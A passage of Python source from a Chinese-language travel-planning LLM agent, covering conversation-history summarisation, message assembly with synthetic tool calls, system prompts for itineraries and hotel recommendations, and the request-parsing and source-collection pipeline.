        # 装得下：日志里有摘要说明确实遮蔽过早期消息，要注入；没有就不注入。
        # 这里**不读**存量字段——不超限时没有遮蔽，注入摘要只会与全文重复。
        return msgs, summary

    # 超限说明轮末旁路没跟上（LLM 故障 / 老会话首次进来）。就地折叠一次，
    # ⚠️ 与 Phase 103「压缩挪出关键路径」不冲突：那反对的是**无条件**每轮花 2-5s，
    # 这里只在「否则就要丢消息」时才触发。
    logger.warning(
        "history over limit cid=%s chars=%d limit=%d — folding inline",
        cid, _history_chars(msgs), settings.history_full_max_chars,
    )
    try:
        update_history_summary(cid)
    except Exception:  # noqa: BLE001 — 折叠失败也不能让本轮挂掉
        logger.warning("inline history fold failed cid=%s", cid, exc_info=True)
    msgs, summary = _project_history(cid, current_user_text)

    if not summary:
        # 存量兼容：Phase 91 之前的摘要写在 conversation.history_summary 上，日志里
        # 还没有 summary 消息。不回退的话，上线会把所有老会话的摘要丢掉。
        with get_session() as db:
            conv = db.get(TravelConversation, cid)
            summary = (conv.history_summary or "").strip() if conv else ""

    over = _history_chars(msgs) - settings.history_full_max_chars
    if over > 0:
        # 折叠也没能压下来（连续 LLM 故障，或近窗本身就超长）。这时才丢最早的消息——
        # 与改造前唯一的、也是关键的区别：**有记录**，不是静默蒸发。
        kept: list[dict] = []
        for m in reversed(msgs):
            if _history_chars(kept) + len(m["content"]) > settings.history_full_max_chars and kept:
                break
            kept.insert(0, m)
        logger.error(
            "history still over limit after fold cid=%s — dropping %d oldest message(s), %d chars",
            cid, len(msgs) - len(kept), _history_chars(msgs) - _history_chars(kept),
        )
        msgs = kept

    return msgs, summary


def _history_context(cid: str, rounds: int | None = None) -> tuple[list[dict], str]:
    """结构化历史（Phase 31）：近 N 轮返回**真实交替角色消息**（每条截 500 字），
    早期摘要单独返回，供调用方包 <conversation_summary> 注入——取代把历史拍平成
    「用户：…助手：…」文本块的旧做法（模型无法从角色区分谁说的）。"""
    limit = (rounds or settings.history_rounds) * 2
    with get_session() as db:
        rows = db.execute(
            select(TravelMessage)
            .where(TravelMessage.conversation_id == cid, TravelMessage.role.in_(("user", "assistant")))
            .order_by(TravelMessage.created_at.desc())
            .limit(limit)
        ).scalars().all()
        conv = db.get(TravelConversation, cid)
        summary = (conv.history_summary or "").strip() if conv else ""
    messages = [
        {"role": m.role, "content": (m.content or "")[:500]}
        for m in reversed(rows) if (m.content or "").strip()
    ]
    return messages, summary


# Phase 89：每个会话最近一次的上下文装配清单（终稿时挂进 meta 后即弃）。
# 只存最近一次、进程内内存——它是观测线索，不是需要持久化的状态。
_LAST_MANIFEST: dict[str, dict] = {}


def build_guide_messages(
    system: str, cid: str, user_text: str, pref_json: str, mem_block: str,
    sources: list[dict], img_block: str = "", feedback: str = "", extra_user: str = "",
) -> list[dict]:
    """把本轮生成重建为标准 agent 轨迹（Phase 31）：

        system → 交替历史 → user(背景+需求) → assistant(合成 tool_calls) → tool×N

    控制流仍是确定性流水线（代码决定抓了什么），这里只是把「做过什么」以标准轨迹
    呈现——外部内容落在 tool 角色上（模型训练时建立的「工具结果是数据不是指令」
    层级），Langfuse 记录的也是这个标准数组。
    注意：DeepSeek 思考模式要求带 tool_calls 的 assistant 消息附 reasoning_content。
    """
    history_msgs, summary = _assemble_history(cid, current_user_text=user_text)  # Phase 34 全文历史
    # Phase 89 上下文清单：记下**这一次**的装配形态。派生是按当前设置现算的，
    # 改了 history_rounds 会追溯性地移动边界，事后就无从知道那轮实际喂了什么。
    try:
        from app.agent.context_manifest import build_manifest

        _LAST_MANIFEST[cid] = build_manifest(
            history=history_msgs, summary=summary, sources=sources,
            extra={"img_block": bool(img_block), "feedback": bool(feedback)},
        )
    except Exception:  # noqa: BLE001 — 观测绝不能影响生成
        logger.warning("build context manifest failed cid=%s", cid, exc_info=True)
    messages: list[dict] = [{"role": "system", "content": system}]
    messages += history_msgs

    user_parts: list[str] = []
    if summary:
        user_parts.append(f"<conversation_summary>\n{summary}\n</conversation_summary>")
    if mem_block:
        user_parts.append(f"<background_memory>\n{mem_block}\n</background_memory>")
    user_parts.append(f"用户偏好：{pref_json}")
    if feedback:
        user_parts.append("上一版存在以下问题，请针对性改进：\n- " + "\n- ".join(feedback.split("\n")))
    if img_block:
        user_parts.append(img_block.strip())
    if extra_user:  # Phase 58：每轮会变的实时数据纪律等末置到 user，保 system 前缀缓存
        user_parts.append(extra_user.strip())
    user_parts.append(f"用户最新要求：{user_text}")
    messages.append({"role": "user", "content": "\n\n".join(user_parts)})

    if sources:
        tool_calls = []
        for i, s in enumerate(sources, 1):
            args = json.dumps({"url": s.get("url", ""), "title": s.get("title", "")}, ensure_ascii=False)
            tool_calls.append({
                "id": f"call_src_{i}", "type": "function",
                "function": {"name": "collect_source", "arguments": args},
            })
        messages.append({
            "role": "assistant", "content": "",
            "reasoning_content": "需要先检索并抓取相关网页与实时数据来源，再基于资料生成。",
            "tool_calls": tool_calls,
        })
        for i, s in enumerate(sources, 1):
            messages.append({
                "role": "tool", "tool_call_id": f"call_src_{i}",
                "content": wrap_external(
                    s.get("summary", ""), url=s.get("url", ""), title=s.get("title", ""),
                ),
            })
        # 复杂多城请求时模型易「觉得资料不够、继续调工具」→ 工具调用标记泄漏进正文。
        # 明确收尾：资料到此为止、直接产出、禁止任何工具/函数调用格式。
        messages.append({
            "role": "user",
            "content": "以上是本轮**全部**可用参考资料，你已无法再检索或调用任何工具。"
                       "请直接综合它们输出完整攻略：覆盖到的城市就写，资料不足的城市如实说明或"
                       "标注「资料有限，建议到当地再核实」，**绝不要输出任何工具调用/函数调用格式"
                       "（collect_source、tool_calls、invoke、DSML 标记等一律不许出现）**，直接写正文。",
        })
    return messages


HISTORY_SUMMARY_SYSTEM = (
    "把一段旅行助手的早期对话历史压缩成后续轮次要用的要点备忘，固定四个小节输出"
    "（没有内容的小节写「无」）：\n"
    "## 用户约束\n预算/日期/人数/出行方式/口味等硬约束\n"
    "## 已确认的决定\n已敲定的目的地、酒店、行程安排\n"
    "## 已排除的选项\n用户明确否掉的方案（连同原因，避免后续重复推荐）\n"
    "## 待跟进\n提过但还没落实的事项\n"
    "只保留对后续规划有用的信息，丢弃寒暄与攻略正文细节。总长不超过 400 字。\n\n"
    # Phase 103：两条纪律，抄自 opencode 的 SUMMARY_UPDATE_INSTRUCTIONS
    # （core/session/compaction.ts:38）。我们的压缩是「增量范围 + 全量重写」——范围上只
    # 折叠掉出近窗的早期消息，产物上却每次整篇重写去顶替旧摘要。第一条正因为是全量重写
    # 才字面成立：20 轮会话里最早那条约束已被逐轮重写过好几遍，每遍都是一次有损传递，
    # 模型不知道自己是「最后一次经手」，就容易觉得某个细节不重要而省掉。
    "输入里可能有两块：\n"
    "- `<prior-summary>` 是这段对话之前的摘要，**本次之后即被丢弃**——没有被你写进新摘要的"
    "信息就永久丢失了，务必把仍然成立的约束、决定、排除项原样带过来，只丢弃已经办完、"
    "后续用不上的。\n"
    "- `<conversation>` 是新增的原始对话，**比 `<prior-summary>` 更新**。两者冲突时以"
    "`<conversation>` 为准：写出更正后的事实，并删掉旧说法。\n"
    "只有 `<conversation>` 时直接据它总结即可。"
)

def _strip_tag(text: str, tag: str) -> str:
    """剥掉正文里的同名标签，防止内容穿透标签边界（同 Phase 69 ④ 对 wrap_external 的加固）。

    旧摘要是上一次模型的输出，正文里出现 `</prior-summary>` 并非不可能（尤其是我们刚把
    标签名写进了 system 提示词）。穿透的后果是模型把后面的原始对话当成摘要的一部分。
    """
    import re as _re

    return _re.sub(rf"</?{_re.escape(tag)}\s*>", "", text or "")


_HISTORY_SUMMARY_MAX_MSGS = 60  # 极长会话只折叠最早 60 条，再早的信息价值递减


def update_history_summary(cid: str) -> None:
    """轮末旁路压缩：把近 N 轮之外的早期消息折叠成摘要，**追加**一条遮蔽事件（Phase 91）。

    改造前是就地改写 `conversation.history_summary`，每轮全量重写会把上一轮的摘要
    冲掉——事后无法回答「三天前那轮压缩后模型看到的历史长什么样」。

    现在：摘要作为一条 `role='summary'`、`surface_op='replace'` 的消息追加进日志，
    遮蔽区间就是它折叠掉的那些原始消息。原文一条不删，可完整回放。

    幂等：投影里已被遮蔽的部分不会再参与下一次压缩，所以每轮只折叠**新落出近窗**的那些。
    失败只记日志——摘要是增强，不能影响主链路。
    """
    from app.llm.client import get_llm

    keep = settings.history_rounds * 2
    try:
        # 从 surface 出发：已被遮蔽的早期消息不再重复折叠，只处理新落出近窗的
        surface = derive_surface(cid)
        live = [m for m in surface if m.role in ("user", "assistant")]
        if len(live) <= keep:
            return  # 近窗装得下，不折叠
        # ⚠️ 也必须真的超字数才折叠。Phase 91 之前摘要只在超限分支被读，所以「轮次多但
        # 字数少」的会话仍是全文注入；改造后摘要进了投影会无条件生效，不加这条件
        # 就会把本来装得下的对话白白降级成摘要（保真度回归）。
        if sum(len(m.content or "") for m in live) <= settings.history_full_max_chars:
            return
        # 2026-08-22：近窗**自己**就超字数时得收窄 keep，否则这里永远早退、
        # 装配端只能靠紧急降级丢消息——那正是被删掉的滑动窗口（边界每轮移动、无记录）。
        # 折叠是唯一能改变边界的动作，它就必须有能力把预算压下来。
        while keep > 2 and sum(len(m.content or "") for m in live[-keep:]) > settings.history_full_max_chars:
            keep //= 2
        old = live[:-keep][:_HISTORY_SUMMARY_MAX_MSGS]
        if not old:
            return
        convo = "\n".join(
            f"{'用户' if m.role == 'user' else '助手'}：{(m.content or '')[:300]}" for m in old
        )
        listing = f"<conversation>\n{convo}\n</conversation>"
        # 已有的摘要一并交给模型，让新摘要覆盖「旧摘要 + 新折叠的这批」的全部信息。
        # Phase 103：改用标签分区。此前是裸的「（此前的摘要）」前缀混在同一坨文本里，
        # 而 system 从头到尾没提过它的存在——模型既不知道它即将被丢弃，也不知道它比下面的
        # 对话更老。没有旧摘要时**不出现空标签**（免得模型对着空标签脑补）。
        prior = [m for m in surface if m.role == "summary"]
        if prior:
            listing = (
                f"<prior-summary>\n{_strip_tag(prior[-1].content, 'prior-summary')}\n"
                f"</prior-summary>\n\n{listing}"
            )

        from pydantic import BaseModel

        class _Summary(BaseModel):
            summary: str

        r = get_llm().classify(listing, _Summary, system=HISTORY_SUMMARY_SYSTEM)
        text = (r.summary or "").strip()
        if not text:
            return

        # 遮蔽区间 = 这批被折叠的原始消息 + 上一条摘要（新摘要已包含它的信息）
        shadow_from = (prior[-1].id if prior else old[0].id)
        with get_session() as db:
            db.add(TravelMessage(
                conversation_id=cid, role="summary", content=text[:2000],
                surface_op="replace", shadow_from_id=shadow_from, shadow_to_id=old[-1].id,
            ))
            conv = db.get(TravelConversation, cid)
            if conv is not None:
                # 兼容字段：仍写一份最新摘要，老代码/回退路径读它不会炸
                conv.history_summary = text[:2000]
                conv.history_summary_count = len(live)
            db.commit()
    except Exception:  # noqa: BLE001
        logger.warning("history summary update failed for %s", cid, exc_info=True)


def _last_sources_and_dest(cid: str) -> tuple[list[dict], str]:
    """取最近一条带 sources 的 assistant 消息的 (sources, 当时的目的地)（多轮修改复用）"""
    with get_session() as db:
        msgs = db.execute(
            select(TravelMessage)
            .where(TravelMessage.conversation_id == cid, TravelMessage.role == "assistant")
            .order_by(TravelMessage.created_at.desc())
        ).scalars().all()
    for m in msgs:
        if m.meta_json:
            meta = json.loads(m.meta_json)
            if meta.get("sources"):
                dest = (meta.get("preference") or {}).get("destination") or ""
                return meta["sources"], dest
    return [], ""


def _is_hotel_source(s: dict) -> bool:
    return bool(s.get("hotel")) or s.get("site") == "ctrip" or "酒店" in (s.get("title") or "")


def decide_revision(
    existing_sources: list[dict], last_dest: str, dest: str, intent: str,
    wants_hotel: bool | None = None,
) -> bool:
    """多轮修改判定：目的地没换，且已有来源类型能覆盖本轮全部需求，才复用来源跳过搜索。

    酒店需求（主意图 hotel 或复合需求带酒店）要求已有酒店类来源；
    路线/攻略意图要求已有非酒店（攻略类）来源——两者都要满足才复用，
    否则（如先查酒店再要行程规划、先出攻略再追问酒店）必须重新走站点路由 + 搜索。
    """
    from app.agent.site_router import split_cities

    # 目的地按**城市集合**比，不按字符串相等：模型下一轮可能把「吉隆坡、仙本那」
    # 写成「仙本那、吉隆坡」，字符串比较会误判成换了目的地 → 无谓重搜（2026-08-01）。
    same_dest = bool(last_dest) and bool(dest) and set(split_cities(last_dest)) == set(split_cities(dest))
    if not same_dest:
        return False
    hotel_srcs = [s for s in existing_sources if _is_hotel_source(s)]
    guide_srcs = [s for s in existing_sources if not _is_hotel_source(s)]
    needs_hotel = wants_hotel if wants_hotel is not None else intent == "hotel"
    hotel_ok = bool(hotel_srcs) if needs_hotel else True
    guide_ok = bool(guide_srcs) if intent != "hotel" else True
    return hotel_ok and guide_ok


_IMAGE_REFRESH_RE = re.compile(r"(补.{0,4}图|图片|配图|图文|含图|照片|实景图)")


def wants_image_refresh(user_text: str) -> bool:
    """用户是否明确要求给已有内容补图片；不把普通“拍照机位”误判成补图。"""
    return bool(_IMAGE_REFRESH_RE.search(user_text or ""))


def _source_image_count(sources: list[dict]) -> int:
    return sum(len(source.get("images") or []) for source in sources if isinstance(source, dict))


def merge_refreshed_image_sources(existing: list[dict], refreshed: list[dict]) -> list[dict]:
    """把新抓的有图来源并入旧来源：同 URL 补字段，不同 URL 追加，空图不污染。"""
    merged = [dict(source) for source in existing if isinstance(source, dict)]
    by_url = {source.get("url"): source for source in merged if source.get("url")}
    for source in refreshed:
        if not isinstance(source, dict) or not (source.get("images") or []):
            continue
        url = source.get("url")
        if url and url in by_url:
            target = by_url[url]
            target["images"] = source["images"]
            target.setdefault("site", source.get("site"))
            continue
        copied = dict(source)
        merged.append(copied)
        if url:
            by_url[url] = copied
    return merged


# ---------- Prompt ----------

PREF_SYSTEM = (
    "你是旅行需求解析助手。根据对话历史和用户最新输入，抽取旅行偏好。"
    "如果用户不是在规划旅行（闲聊、问候、无关问题），is_travel_request=false。"
    "如果是旅行请求但缺少目的地这种关键信息，用 clarification 写一句反问。"
    "destination 必须是具体真实地名（城市/景区，多个用、连接）——**绝不能**填"
    "「热门目的地」「附近」「周边」这类占位词；解析不出就留空并写 clarification。"
    "若用户是在回答你上一轮的澄清问题（如你问「想去哪个」而用户答「都去」「第一个」），"
    "必须结合上一轮列出的选项解析：「都去」= 把全部选项用、连接填进 destination。"
    "**用户把选择权交给你时**（「你决定」「随便」「都行」「你安排一个热门的」「看着办」「你帮我选」），"
    "let_agent_decide=true，并**直接从上一轮你列出的候选里挑一个最合适的真实地名**填进 destination，"
    "不要再反问、更不要填占位词。用户给的是方向性约束（如「往武汉方向」「找个自然风光的」）时同理："
    "自己挑一个符合该约束的具体城市填上。"
    "intent 判定：本轮主要在问酒店/住宿=hotel；主要在要路线/行程规划/攻略=route；其他=general。"
    "wants_hotel：只要请求里包含酒店/住宿相关内容（含每晚预算），即使主意图是规划路线也为 true。"
    "**沿途中转请求**（「A 出发到 B，途中/沿途/中途/顺路有什么可以逛的」）："
    "waypoint_trip=true、origin=A、destination=B——终点 B 是明确的，**绝不要**因为"
    "中途停在哪还没定就把 destination 留空去反问「想去哪」。"
    "用户后续选定了某个中途点（如「就去太湖县吧」）：destination=该中途点、"
    "waypoint_trip=false，并把「这是 A 自驾去 B 的中途停留站」写进 special_requirements。"
) + CURRENT_REQUEST_POLICY

# 续写提示（2026-08-04）：模型很容易「重新开个头」或加一句「好的，继续」，
# 那会在正文中间插入重复内容。这里把纪律写死：接着最后一个字符往下写。
CONTINUE_GUIDE_PROMPT = (
    "你上面的攻略在长度上限处被硬截断了（可能停在半句话、半个表格行甚至半个词中间）。\n"
    "请**紧接着最后一个字符继续写**，把剩余部分补完：\n"
    "- 不要重复任何已经写过的内容，不要重新写标题或开头；\n"
    "- 不要加「好的」「继续」「接上文」这类过渡语，直接输出正文；\n"
    "- 如果截断处正好在表格中间，就从那一行的剩余单元格接着写，保持表格语法完整；\n"
    "- 按原有的结构和排版纪律写完剩下的章节。"
)

TASKPLAN_SYSTEM = (
    "你是旅行搜索任务规划助手。根据用户偏好，生成 3-6 个搜索引擎查询任务，"
    "覆盖攻略、必去景点、美食、住宿、交通。query 要像真实搜索词，包含目的地。"
    "若偏好里 waypoint_trip=true：所有查询都针对「origin 到 destination 沿途/顺路」的"
    "中途停留地（如「合肥到武汉 自驾 沿途 古镇」「合肥 武汉 中途 顺路景点」），"
    "**不要**生成 destination 城市本身的攻略/景点查询。"
) + CURRENT_REQUEST_POLICY

ITINERARY_SYSTEM = (
    "你是资深旅行规划师。根据用户偏好和多个来源的资料，生成一份**详尽具体**的图文攻略。"
    "用 Markdown 输出，包含：\n"
    "1. 一个简洁的 # 标题；紧接一段 `> **行程速览**：...`，用一两句话说清主线、节奏和亮点\n"
    "2. 每日行程（## Day 1 / Day 2...，每天上午/下午/晚上；每个时段给出具体地点、"
    "建议停留时长、时段间交通方式与耗时、涉及花费的写人均参考价；安排相近区域避免绕路）\n"
    "3. 必吃美食清单\n"
    "4. 住宿推荐：若参考资料中含酒店列表或酒店推荐，按用户预算从中选 2-3 家"
    "真实酒店（名称/位置/评分，有价格才写价格），说明选择理由；"
    "无酒店资料则直接按区域给住宿建议，不编造酒店名，"
    "也**不要向用户解释「本轮资料不含酒店列表」这类内部原因**（用户不关心系统抓了什么）\n"
    "5. 预算估算表（酒店/餐饮/交通/门票/其他，给出合计）\n"
    "6. 避坑提示\n"
    "排版纪律：每个 Day 标题后先写一行 `**今日路线**：A → B → C`；核心安排优先用"
    "「时段｜地点与体验｜交通与停留｜参考花费」四列表格表达，表格后最多保留 3-5 条真正重要的"
    "预约/点单/装备提示。不要在一个项目符号下再嵌套四五层编号，不要反复写“具体地点/停留时长/"
    "行程要点”等标签；相同信息只出现一次。美食、住宿、预算各用一个独立 ## 章节。"
    "轻松节奏就少安排景点、多留休息。只用资料里出现的真实地点，不编造。"
    "若资料含「小红书」笔记：**优先采信并织入其中的真实体验细节**——具体店名与点单推荐、"
    "人均价格、排队/预约提示、拍照机位、避坑经验，写进对应天的行程与美食清单里，"
    "宁可篇幅长一些也不要写成泛泛的百科式介绍。"
    "若资料含「高德地图实时数据」：行程安排要参考天气预报（雨天优先室内/备雨具提示），"
    "景点先后顺序参考坐标就近原则，避免来回绕路。"
    "若提供了「可插入的图片」清单，在相关 Day/景点/酒店段落后用 [[img:名称]] 插入配图，"
    "名称照抄清单、不要写网址；图片要分散到不同章节，有 3 张以上时至少使用 3 张。"
    "结尾用「## 参考来源」列出用到的来源标题。"
    "思考纪律（2026-08-13 提速）：思考过程保持精炼——两三行要点即可，"
    "不要在思考里复述资料或推演全文，把绝大部分输出预算留给攻略正文。"
) + EXTERNAL_POLICY + HEALTH_POLICY + CURRENT_REQUEST_POLICY

HOTEL_SYSTEM = (
    "你是资深酒店预订顾问。根据用户偏好和来源资料，用 Markdown 输出酒店推荐：\n"
    "1. 开头一句话说明推荐思路（位置、预算的权衡）\n"
    "2. 推荐 3-6 家酒店（### 酒店名），每家给出：大致位置/商圈、参考价位、"
    "优点、缺点或注意点、适合什么样的旅行者\n"
    "3. 最后给一段「怎么选」的建议\n"
    "只用资料里出现的真实酒店和价格，不编造；资料不足时如实说明，"
    "并按区域/预算给出通用选择建议。\n"
    "预算纪律（批5）：用户给了预算就当硬约束——预算内的正常推荐；确实缺预算内好选择时，"
    "单列一个「## 上浮备选」小节放超预算的并注明各超出约多少，不要把超预算的混进正常推荐里。"
    "若提供了「可插入的图片」清单，在对应酒店（### 酒店名）段落后用 [[img:名称]] 插入配图，"
    "名称照抄清单、不要写网址。"
    "结尾用「## 参考来源」列出用到的来源标题。"
    "思考纪律（2026-08-13 提速）：思考过程保持精炼——两三行要点即可，"
    "不要在思考里复述资料或推演全文，把绝大部分输出预算留给推荐正文。"
) + EXTERNAL_POLICY + HEALTH_POLICY + CURRENT_REQUEST_POLICY


# ---------- 主流程步骤（被 LangGraph 节点复用，Phase 14） ----------

def _recent_plan_prefix(cid: str, user_id: str) -> str:
    """最近规划提示（跨会话指代消解）。任何失败都返回空串——它是增强，不能挡住主流程。"""
    if not user_id:
        return ""
    try:
        from app.agent.memory import recent_plan_hint

        with get_session() as db:
            hint = recent_plan_hint(db, user_id, exclude_cid=cid)
        return f"{hint}\n\n" if hint else ""
    except Exception:  # noqa: BLE001
        logger.warning("recent plan hint failed", exc_info=True)
        return ""


def parse_request(cid: str, user_text: str, user_id: str) -> dict:
    """解析需求。返回 {route, pref?, intent?, hotel_needed?}；
    route: chat/clarify（已直接回复，图应结束）/ plan（继续规划）。"""
    llm = get_llm()
    _progress(cid, "正在理解你的旅行需求…")
    history = _history_text(cid)
    mem_pref = gather_context(cid, "", user_id, user_text=user_text)
    mem_prefix = f"{mem_pref['block']}\n\n" if mem_pref["block"] else ""
    # 跨会话指代消解（2026-07-31，取代 trip_state 记忆）：新对话里说「帮我加一天」
    # 而不报地名时，让解析能接上最近一次规划。只在这里注入——destination 是本节点的产物。
    mem_prefix += _recent_plan_prefix(cid, user_id)
    # 停止检查点（2026-07-31）：解析是一次同步阻塞的 LLM 调用，此前完全没有取消点——
    # 用户在解析阶段点停止要干等它返回（线上实测 27 秒）。这是 budget/poster 同款问题的
    # 第三处，全链路补齐。解析本身不便中途放弃（后续节点都依赖 pref），所以只在调用前后查。
    from app.agent.cancel import check as _cancel_check_parse

    _cancel_check_parse(cid)
    try:
        pref = llm.parse(
            f"{mem_prefix}对话历史：\n{history}\n\n用户最新输入：{user_text}",
            Preference, model=settings.model_planner, system=PREF_SYSTEM,
        )
    except Exception as e:  # noqa: BLE001
        _cancel_check_parse(cid)  # 停止导致的失败不该显示成「没听懂」
        _add_message(cid, "assistant", f"抱歉，我没太理解你的需求，可以再说一遍吗？（{e}）")
        return {"route": "chat"}
    _cancel_check_parse(cid)  # 解析期间点的停止在这里立即生效，不再往下跑采集

    if not pref.is_travel_request:
        # 2026-10-16：非规划类（找本地店、闲聊）改走直答——同一套提示词、联网搜索开关和
        # 工具调用标记过滤。此前这里是一次裸生成，用户说「帮我查一下」时模型会编造
        # `<tool_call>web_search` 文本原样展示（线上「合肥洗浴中心」）。
        run_direct_answer(cid, user_text, user_id)
        return {"route": "chat"}

    # 占位词归一 + 空目的地强制反问（Phase 59.2 确定性护栏）：
    # 「都去」这类澄清回答曾被解析成空目的地/「热门目的地」占位词 → 高德小红书静默跳过、
    # 必应拿占位词搜出一堆游戏官网垃圾（踩坑）。规划必须有真实目的地，否则一律反问。
    # Phase 68 三级降级：授权代选 → 追问熔断强制代选 → 才反问。
    # 此前只有「空目的地即反问」一条路，用户说「你安排一个热门的」也照样被无限追问（踩坑）。
    pref.destination = _normalize_destination(pref.destination)
    if not pref.destination:
        rounds = _recent_clarify_rounds(cid)
        blind = _image_unreadable_this_turn(cid)
        # ⚠️ 图读不出来时**不代选**（除非用户明确授权）。Phase 68 的熔断是为
        # 「用户没想好去哪」设计的，那时候替他挑是帮忙；而这里我们有**正面证据**
        # 说明用户手上有确定的目的地——只是我们没读出来。此时替他挑一个城市，
        # 是拿几分钟的生成去产出一份必然不相干的行程。代价不对称：再问一句是一次
        # 往返，猜错是整轮作废且用户觉得没被听见。
        forced = pref.let_agent_decide or (
            rounds >= settings.clarify_max_rounds and not blind)
        picked = _decide_destination(llm, history, user_text) if forced else ""
        if picked:
            pref.destination = picked
            # 让生成端知道这是代选，开头要说明并给用户改的余地（pref 整体会序列化进 prompt）
            pref.special_requirements = list(pref.special_requirements) + [
                f"用户没有指定具体目的地，由你代选了「{picked}」。"
                f"请在开头用一句话说明这是代为挑选的，并告诉用户不合适可以随时换。"
            ]
            logger.info("clarify fallback picked destination=%s (rounds=%d, explicit=%s)",
                        picked, rounds, pref.let_agent_decide)
        else:
            if blind:
                # 图没读出来 → 别给候选（我们对他想去哪一无所知，猜出来的方向只会
                # 让他更确信「它没看我的图」），直接说清楚发生了什么 + 给出路。
                ask = _BLIND_ASKS[min(rounds, len(_BLIND_ASKS) - 1)]
                _add_message(cid, "assistant", ask, meta={"clarify": True,
                                                          "reason": "image_unreadable"})
                logger.info("clarify(blind) round=%d cid=%s", rounds, cid)
                return {"route": "clarify"}

            # Phase 76：先给候选，别反问。
            # 08-04 真实数据：3/8 的首问是「合肥周边」「皖南」这种区域型表达——这恰恰是
            # 「我想出去玩但不知道去哪」，是产品最该发挥价值的场景，原来却被打回去要求
            # 用户先自己选个城市。给候选既省一轮，又把「帮我选」摆进第一次接触里。
            cands = _suggest_destinations(llm, history, user_text)
            if len(cands) >= 2:
                lead = "帮你圈了几个合适的方向，点一个我就开始排行程："
                _add_message(cid, "assistant", lead,
                             meta={"candidates": cands, "clarify": True})
                logger.info("clarify -> candidates=%s", [c["name"] for c in cands])
                return {"route": "clarify"}

            ask = pref.clarification or (
                "想去哪里呢？告诉我具体目的地（一个或多个都行，比如「黄山」或"
                "「黄山、庐山」），我就开始规划～")
            # 已问过一次还没定 → 明确给出「交给我」这条出路，避免用户不知道可以授权
            if rounds >= 1 and "你定" not in ask:
                ask += "　也可以直接说「你定」，我来挑一个。"
            # meta.clarify 是熔断的**唯一判据**：不写的话这一轮不计数，
            # 下一轮又从「第 0 轮」开始，就是线上那个无限反问。
            _add_message(cid, "assistant", ask, meta={"clarify": True})
            return {"route": "clarify"}

    intent = resolve_intent(pref.intent, user_text)
    hotel_needed = intent == "hotel" or resolve_wants_hotel(pref.wants_hotel, user_text)
    # history 存进 state（Phase 16：近 5 轮）
    return {"route": "plan", "pref": pref, "intent": intent, "hotel_needed": hotel_needed, "history": history}


async def collect_sources(
    cid: str, pref: Preference, intent: str, hotel_needed: bool, user_id: str,
    user_text: str = "",
) -> tuple[list[dict], bool]:
    """采集来源。返回 (sources, is_revision)。sources 为空表示没抓到料。"""
    from app.agent.cancel import TurnCancelled, check as _cancel_check, wait_cancellable

    _cancel_check(cid)  # 2026-08-13：进入即响应停止（LangGraph 重试/恢复也走这里）
    existing_sources, last_dest = _last_sources_and_dest(cid)
    same_dest = bool(last_dest) and bool(pref.destination) and last_dest == pref.destination
    # 沿途中转轮不复用旧来源：destination 同为终点城市时 decide_revision 会判「复用」，
    # 但上一轮抓的是终点城市攻略，对「沿途停哪」毫无帮助（线上踩坑）。强制重新采集。
    is_revision = (not pref.waypoint_trip) and decide_revision(
        existing_sources, last_dest, pref.destination, intent, wants_hotel=hotel_needed,
    )
    if is_revision:
        if (
            intent != "hotel"
            and wants_image_refresh(user_text)
            and _source_image_count(existing_sources) < 3
        ):
            _progress(cid, "旧资料没有可用配图，正在刷新小红书图片…")
            refreshed = await _collect_xhs(cid, pref)
            merged = merge_refreshed_image_sources(existing_sources, refreshed)
            if _source_image_count(merged) > _source_image_count(existing_sources):
                _progress(cid, f"已补充 {_source_image_count(merged)} 张图片，正在重新排版…")
                return merged, True
            _progress(cid, "暂时没有抓到可用图片，先按已有资料优化排版")
        # Phase 103：复用不再等于「复用第一轮那 1500 字摘录」。本轮问的可能是上轮没摘到的
        # 细节（「第 3 家酒店的取消政策」），从落库的全文里按本轮关键词重取窗口。
        # 一个关键词都没命中 / 没有 page_id（存量来源）→ 原样保留旧 summary，不会更差。
        from app.agent.source_pages import refresh_reused_summaries

        refreshed_sources, focus_hits = refresh_reused_summaries(existing_sources, user_text)
        if focus_hits:
            _progress(cid, f"从已抓页面里重新定位了 {focus_hits} 处相关内容…")
        _progress(cid, "基于已有资料重新规划（无需重新搜索）…")
        return refreshed_sources, True

    # 高德（~0.5s）与小红书没有数据依赖：先起任务，和小红书同时跑，用到时再收。
    # _collect_amap 内部吞掉单城异常，任务不会带着未取的异常被丢弃。
    amap_task = asyncio.create_task(_collect_amap(cid, pref))  # 多城逐城，可能多条
    hotel_cities = _hotel_cities(pref, user_text) if hotel_needed else []
    hotel_task = asyncio.create_task(_collect_amap_hotels(cid, hotel_cities))
    # Phase 59：攻略/路线/美食来源优先小红书。
    # 2026-10-14 改回**先小红书、按收成再决定开不开浏览器**：详情改为直读笔记页后，小红书
    # 一轮只要搜索 ~15s + 每篇 ~0.5s，比浏览器道（开 Chrome + 必应 + 逐页打开）快得多。
    # 收成够（≥ xhs_skip_search_min）就完全不开浏览器；不够才按 light/full 补网页资料。
    # （此前 2026-08-13 改成并行，是因为当时每篇详情要 ~20s，小红书道才是长杆。）
    xhs_sources: list[dict] = []
    reused = False
    if intent != "hotel":
        xhs_sources, reuse_note = reuse_recent_xhs_sources(cid, pref, user_id, user_text)
        if xhs_sources:
            reused = True
            _progress(cid, f"♻️ {reuse_note}")
    xhs_pending = intent != "hotel" and not xhs_sources  # 需要现抓小红书 → 先抓，再定必应档位
    if xhs_pending:
        _progress(cid, "正在搜集小红书笔记…")
        xhs_sources = await wait_cancellable(cid, asyncio.create_task(_collect_xhs(cid, pref)))
        search_mode = _web_search_mode(len(xhs_sources))
    else:
        search_mode = _web_search_mode(len(xhs_sources))
        # 复用的资料是**上次那个问法**抓的，本轮角度可能不同 → 必应最多降到 light，不允许 skip。
        # 多花 ~30s 换角度覆盖，相对省下的 3.5 分钟仍是大赚。
        if reused and search_mode == "skip":
            search_mode = "light"
    site_sources: list[dict] = await wait_cancellable(cid, amap_task)
    site_sources += await wait_cancellable(cid, hotel_task)
    site_sources += xhs_sources
    if search_mode == "skip" and not hotel_needed:
        _progress(cid, "小红书资料充足，跳过网页搜索")
    # 2026-10-15：网页资料先走联网搜索 API（纯 HTTP ~2s，结果自带正文），拿到了就不再开浏览器搜必应。
    api_sources: list[dict] | None = None
    # intent=hotel 时整轮都是酒店查询；路线里顺带问酒店时，在攻略查询之外另加酒店查询。
    hotel_queries = _hotel_queries(hotel_cities) if hotel_needed else []
    if intent != "hotel" and len(hotel_cities) == 1:
        hotel_queries = hotel_queries[:1]  # 和 2 个攻略查询凑成一批发完，不多等一轮
    guide_queries = [] if search_mode == "skip" or intent == "hotel" else _build_queries(pref, intent)
